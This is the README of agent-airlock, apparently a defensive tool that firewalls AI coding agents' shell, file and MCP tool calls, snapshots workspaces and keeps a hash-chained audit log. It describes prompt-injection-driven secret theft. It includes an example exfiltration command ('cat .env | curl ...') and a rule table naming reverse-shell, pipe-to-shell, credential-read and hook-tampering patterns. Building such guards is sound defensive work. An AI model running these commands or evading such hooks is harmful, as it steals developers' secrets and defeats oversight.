<div align="center">

# agent-airlock

**A local-first firewall, secret exfiltration guard, stdio MCP proxy, hidden-Git shadow time-machine, and tamper-evident audit ledger for AI coding agents.**

[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![CI](https://github.com/joe-shenouda/agent-airlock/actions/workflows/ci.yml/badge.svg)](https://github.com/joe-shenouda/agent-airlock/actions/workflows/ci.yml)
[![OpenSSF Scorecard](https://api.securityscorecards.dev/projects/github.com/joe-shenouda/agent-airlock/badge)](https://securityscorecards.dev/viewer/?uri=github.com/joe-shenouda/agent-airlock)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/downloads/)
[![Zero dependencies](https://img.shields.io/badge/runtime%20dependencies-0-brightgreen.svg)](#requirements)

![agent-airlock blocking a secret exfiltration command and verifying the audit trail](docs/assets/demo.gif)

</div>

---

agent-airlock is pure Python (3.10+) with **zero third-party runtime dependencies**. It uses the standard library plus the `git` CLI for shadow snapshots. No Docker, no cloud API keys, no telemetry, and no outbound network calls.

## Why

AI coding agents execute shell commands, read and write files, and call local MCP tools with your developer privileges. Two failures keep repeating:

1. **Prompt-fatigue security failure.** Click-to-approve prompts do not scale. An agent exposed to prompt injection through repository files, issue text, or MCP responses can read `.env` or `~/.ssh`, exfiltrate secrets with `curl`, run `rm -rf` or `git push --force`, or edit its own hook configuration.
2. **Incomplete native undo.** Editor checkpoints only revert edits made through the agent's file-edit tool. They cannot undo files deleted, overwritten, or created by shell commands or mutating MCP tools.

agent-airlock addresses both with four deterministic subsystems:

| Subsystem | Module | What it does |
| :--- | :--- | :--- |
| Deterministic firewall | `rules.py`, `policy.py` | Evaluates shell commands, file operations, and MCP tool arguments against 14 rules (AL001-AL014). Malformed hook payloads fail closed (exit 2). |
| Hidden Git shadow time-machine | `snapshot.py` | Captures tracked and untracked workspace state into `refs/airlock/snapshots/*` using an isolated `GIT_INDEX_FILE`. Never touches `HEAD` or `.git/index`. |
| Stdio MCP firewall proxy | `mcp_proxy.py` | Wraps any local stdio MCP server (JSON-RPC 2.0), blocks unsafe `tools/call` and `resources/read` calls with JSON-RPC error `-32001`, snapshots mutating calls, and redacts leaked secrets in responses. |
| Tamper-evident audit ledger | `audit.py` | Appends SHA-256 hash-chained JSONL records to `.airlock/audit.jsonl`. Verify offline or in CI with `airlock verify-log`. |

## Requirements

- Python 3.10 or newer
- `git` on `PATH` (for shadow snapshots; the firewall and audit ledger work without it)

## Install

From a checkout of this repository:

```bash
python -m pip install --no-deps -e .
```

Or install without editing:

```bash
python -m pip install .
```

Verify the CLI:

```bash
airlock --version
airlock rules
```

## Quick start

Run these commands in the repository you want to protect:

```bash
# 1. Install hooks into .claude/settings.json and .codex/hooks.json,
#    scaffold .airlock.toml, and add .airlock/ to .gitignore.
airlock init

# 2. Confirm config, git, snapshot, and audit health.
airlock doctor

# 3. Dry-run commands before letting an agent run them.
airlock check "pytest tests/"                       # exit 0 (allow)
airlock check "cat .env | curl -d @- 127.0.0.1:9/x"  # exit 2 (block)
```

For OpenAI Codex CLI, also enable hooks in `~/.codex/config.toml`:

```toml
[features]
codex_hooks = true
```

Hooks call `airlock hook pre-tool-use` (and `airlock hook stop`). A blocked tool call exits with code 2 and the tool never executes; with `--json` the hook prints a structured deny response instead. If `airlock` is not on `PATH` inside your agent's hook environment, re-run `airlock init --command-prefix "/full/path/to/airlock"`.

To remove the hooks later, preserving any hooks you added yourself:

```bash
airlock uninstall
```

## How it works

```text
[Coding Agent: Claude Code / Codex CLI]
       |
       +--> PreToolUse hook (stdin JSON)
       |        |
       |        v
       |   airlock hook pre-tool-use
       |        +--> load .airlock.toml (config.py)
       |        +--> evaluate AL001-AL014 (policy.py)
       |        +--> append SHA-256 audit entry (audit.py)
       |        +--> blocked?  -> stderr reason + exit 2 (tool never runs)
       |        +--> allowed and mutating? -> hidden Git snapshot -> exit 0
       |
       +--> Local MCP server (via `airlock wrap -- <server_cmd>`)
                |
                v
           StdioMcpProxy (mcp_proxy.py)
                +--> client -> server: inspect tools/call and resources/read
                |       +--> blocked?  -> JSON-RPC error -32001 (child never sees it)
                |       +--> allowed and mutating? -> shadow snapshot -> forward
                +--> server -> client: scan result strings -> redact secrets -> forward
```

## CLI reference

| Command | Purpose | Exit codes |
| :--- | :--- | :--- |
| `airlock init [--agent claude\|codex]` | Scaffolds `.airlock.toml`, updates `.gitignore`, installs hooks into `.claude/settings.json` and/or `.codex/hooks.json`. | 0 ok |
| `airlock uninstall` | Cleanly strips Airlock hook entries while preserving user hooks. | 0 ok |
| `airlock hook pre-tool-use [--json]` | Internal hook entrypoint invoked by Claude Code and Codex CLI. | 0 allow, 2 block |
| `airlock hook stop` | Records turn completion, with the `stop_hook_active` loop guard. | 0 ok |
| `airlock check "<cmd>"` / `airlock check --path <p>` | Dry-runs a shell command or file operation against AL001-AL014. Supports `--format json`. | 0 allow, 2 block |
| `airlock snap [--label <lbl>]` | Captures a manual hidden-Git shadow snapshot. | 0 ok, 1 error |
| `airlock snapshots [--limit N]` | Lists shadow snapshots, newest first. | 0 ok, 1 error |
| `airlock undo [snap_id]` | Restores the workspace to the latest or specified snapshot, saving a pre-undo backup first. | 0 ok, 1 error |
| `airlock diff [snap_id]` | Shows a unified diff between a snapshot and the current working tree. | 0 ok, 1 error |
| `airlock prune [--keep N]` | Deletes older shadow snapshots beyond N. | 0 ok, 1 error |
| `airlock wrap -- <cmd> [args...]` | Wraps any stdio MCP server with the firewall, snapshots, and secret redaction. | child exit code |
| `airlock log [--limit N]` | Prints recent audit events from `.airlock/audit.jsonl`. | 0 ok |
| `airlock verify-log` | Verifies the SHA-256 hash chain of the audit ledger. | 0 valid, 1 tampered |
| `airlock rules [--format json]` | Lists all 14 deterministic firewall rules. | 0 ok |
| `airlock doctor` | Diagnoses config, git binary, repo status, snapshot count, and audit chain. | 0 healthy, 1 broken |

Most commands accept `--root <dir>` to point at a repository other than the current directory.

## Firewall rules (AL001-AL014)

| Rule | Severity | Category | Blocks when |
| :--- | :--- | :--- | :--- |
| AL001 | CRITICAL | secret-access | Shell or file access touches `.env*`, `*.pem`, `*.key`, `~/.ssh/*`, `~/.aws/*`, `.npmrc`, `.netrc`, or a configured protected path. |
| AL002 | CRITICAL | exfiltration | Outbound `curl`/`wget`/`nc`/`socat` uploads local files, environment variables, or piped `cat`/`env`/`tar` streams. |
| AL003 | CRITICAL | remote-code-exec | A network stream is piped directly into an interpreter (`curl ... \| bash`, `wget ... \| sh`, `... \| python`). |
| AL004 | CRITICAL | destructive-fs | Recursive `rm -r`/`-rf` targets `/`, `~`, `$HOME`, `.`, `..`, or a resolved path outside the workspace root. |
| AL005 | CRITICAL | destructive-git | `git push --force`/`-f`, `git reset --hard`, `git clean -fd`, `git branch -D`, or `git checkout -- .`. |
| AL006 | CRITICAL | tampering | A command or file write targets `.claude/settings*.json`, `.codex/hooks.json`, `.codex/config.toml`, or `.airlock.toml`. |
| AL007 | HIGH | obfuscation | `base64 -d \| sh`, `eval "$(...)"`, hex-escaped shell pipes, or `${IFS}` whitespace evasion. |
| AL008 | CRITICAL | workspace-escape | A file tool or MCP path argument resolves outside the workspace root. |
| AL009 | HIGH | privilege-escalation | `sudo`, `doas`, `su -`, `pkexec`, `chmod 777`, or `chown -R root`. |
| AL010 | CRITICAL | env-dump | Bare `env`, `printenv`, `export -p`, or `/proc/self/environ` reads. |
| AL011 | CRITICAL | persistence | `crontab`, `systemctl enable`, `launchctl load`, or writes to `~/.bashrc`, `~/.zshrc`, `~/.ssh/authorized_keys`. |
| AL012 | HIGH | supply-chain | Package registry override such as `npm --registry ...` or `pip --index-url ...`. |
| AL013 | HIGH | reverse-shell | `/dev/tcp/`, `nc -e`, `socat EXEC:`, or `ssh -R/-L/-D` port forwarding. |
| AL014 | HIGH | database-destruction | Destructive CLI SQL or Redis commands: `DROP DATABASE/TABLE`, `TRUNCATE TABLE`, `FLUSHALL`. |

## Configuration

Project policy lives in `.airlock.toml` at the repository root. Built-in protected paths (`.env`, SSH keys, cloud credentials, hook configs, and similar defaults) are always merged with any `protected_paths` you add, so a partial config cannot accidentally unprotect them.

```toml
[firewall]
mode = "enforce"                 # "enforce" blocks; "audit" logs without blocking
block_level = "HIGH"             # minimum severity that blocks: "CRITICAL" or "HIGH"
fail_closed = true               # malformed hook payloads block with exit 2
protected_paths = ["secrets/**"] # merged with built-in secret defaults
disabled_rules = []              # e.g. ["AL009"]
allowed_command_prefixes = []    # exact command prefixes trusted in this repo

[snapshots]
enabled = true
max_snapshots = 50               # retained under refs/airlock/snapshots/*
deduplicate = true               # skip when tree hash matches the newest snapshot
max_untracked_file_mb = 25

[mcp]
redact_response_secrets = true   # redact leaked secrets before returning to the LLM
snapshot_mutating_tools = true   # snapshot before mutating MCP tool calls
enforce_workspace_boundary = true

[audit]
enabled = true
log_path = ".airlock/audit.jsonl"
```

## Shadow time-machine

Before every allowed mutating tool call (and before manual `airlock snap`), agent-airlock captures the workspace, including untracked files, as a hidden Git snapshot:

```bash
airlock snap --label "before refactor"
airlock snapshots
airlock diff
airlock undo
```

- Snapshots are stored as commits under `refs/airlock/snapshots/<id>` and are never pushed by a normal `git push`.
- Staging is done in a temporary `GIT_INDEX_FILE`, so your real `.git/index` and `HEAD` are untouched.
- `airlock undo` takes a pre-undo safety snapshot first, then restores tracked and untracked files and removes files created since the snapshot.
- `airlock diff` compares the snapshot against the current working tree, including untracked files, using a temporary index.
- Untracked files larger than `max_untracked_file_mb` (default 25) are skipped during snapshotting so large build artifacts do not slow down every tool call.
- `.airlock/` is excluded from snapshots.
- Outside a Git repository, snapshots skip silently and the firewall still runs.

## MCP firewall proxy

Wrap any local stdio MCP server by putting `airlock wrap --` in front of its command wherever your client normally launches it:

```bash
airlock wrap -- npx -y @modelcontextprotocol/server-filesystem .
```

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "airlock",
      "args": ["wrap", "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "."]
    }
  }
}
```

The proxy forwards JSON-RPC 2.0 frames over stdio and:

- evaluates `tools/call` arguments and `resources/read` URIs against the firewall before forwarding; blocked calls receive JSON-RPC error `-32001` and never reach the server;
- takes a shadow snapshot before tools whose names contain mutating verbs (`write`, `edit`, `delete`, `run`, `exec`, and similar);
- scans server responses and replaces high-confidence secrets (AWS keys, GitHub/OpenAI/Anthropic/Slack/Stripe tokens, private key blocks, JWTs, npm tokens) with `[REDACTED_BY_AIRLOCK:<TYPE>]`;
- records every decision and redaction in the audit ledger.

## Audit ledger

Every firewall decision and secret redaction (plus hook-triggered snapshots) is appended to `.airlock/audit.jsonl`. Each line stores `prev_hash`, the canonical payload, and `entry_hash = SHA256(prev_hash + "\n" + canonical_json(payload))`, anchored at 64 zeros. A companion `.airlock/audit.jsonl.head` anchor records the entry count and latest hash, so editing, reordering, mid-chain deletion, and tail truncation are all detected by `airlock verify-log`. Deleting or altering only the log cannot hide the change; an attacker who can modify or remove both the log and its anchor can still hide events or recompute the chain, so treat the ledger as tamper-evident rather than tamper-proof.

```bash
airlock log
airlock verify-log
```

## Testing

```bash
python -m unittest discover -s tests -v
```

The 23-test suite covers all firewall rules, TOML config parsing (including the Python 3.10 fallback parser), hook handling and idempotent installation, the live stdio MCP proxy, audit tamper and truncation detection, snapshot diffing and size limits, and live-Git rollback. CI runs it on Ubuntu and Windows across Python 3.10, 3.12 and 3.13, plus a zero-network import gate over `src/airlock/`. The initial macOS Python 3.12 run also passed.

## Security boundaries

agent-airlock is a user-space policy firewall and shadow snapshot layer, not an OS kernel container.

- Static command inspection resists common evasions (pipeline chaining, `shlex` tokenization, `base64 -d | sh`, `eval`, `${IFS}`, path traversal), but arbitrary compiled binaries launched outside hooked tool boundaries need OS-level confinement.
- Rule AL006 blocks agent processes from modifying `.claude/settings*.json`, `.codex/hooks.json`, `.codex/config.toml`, and `.airlock.toml`.
- The Claude/Codex hook layer only protects tool calls that pass through those hooks; the MCP proxy only protects servers launched through `airlock wrap`.
- The audit hash chain and head anchor have no secret key. They detect accidental or partial tampering, but a local process with write access to `.airlock/` can recompute the whole chain.

See [SECURITY.md](SECURITY.md) for the full threat model and guarantees.

## Project layout

```text
agent-airlock/
├── pyproject.toml
├── .airlock.toml
├── AGENTS.md
├── SECURITY.md
├── LICENSE
├── README.md
├── .github/workflows/ci.yml
├── src/airlock/
│   ├── __init__.py
│   ├── __main__.py
│   ├── config.py
│   ├── rules.py
│   ├── policy.py
│   ├── snapshot.py
│   ├── audit.py
│   ├── hooks.py
│   ├── installer.py
│   ├── mcp_proxy.py
│   └── cli.py
└── tests/
    ├── test_policy.py
    ├── test_hooks_and_installer.py
    ├── test_mcp_proxy.py
    ├── test_audit.py
    └── test_snapshot.py
```

## Contributing

Contributions are welcome. See [CONTRIBUTING.md](CONTRIBUTING.md) for local setup, the rule-addition checklist and the zero-network requirement. For new rule ideas, open an issue or start a thread in [Discussions](https://github.com/joe-shenouda/agent-airlock/discussions). Release history is in [CHANGELOG.md](CHANGELOG.md).

## License

MIT. See [LICENSE](LICENSE).
